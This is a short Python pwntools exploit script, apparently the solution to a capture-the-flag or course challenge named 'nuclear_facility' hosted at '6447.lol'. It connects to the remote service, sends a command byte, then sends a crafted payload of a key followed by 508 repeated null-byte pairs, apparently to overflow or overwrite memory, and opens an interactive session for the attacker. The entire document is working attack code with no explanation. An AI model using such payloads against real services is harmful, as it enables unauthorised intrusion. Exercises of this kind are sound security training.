from pwn import *

host = "6447.lol"
port = "5002"
local = "./nuclear_facility"
from pwn import *

p = remote(host, port)
# p = process(local)

p.sendline(b'U')
key = b'FW12'
result = b'\x00\x00'
print(list(result))
payload = key + result * 508
p.sendline(payload)

p.interactive()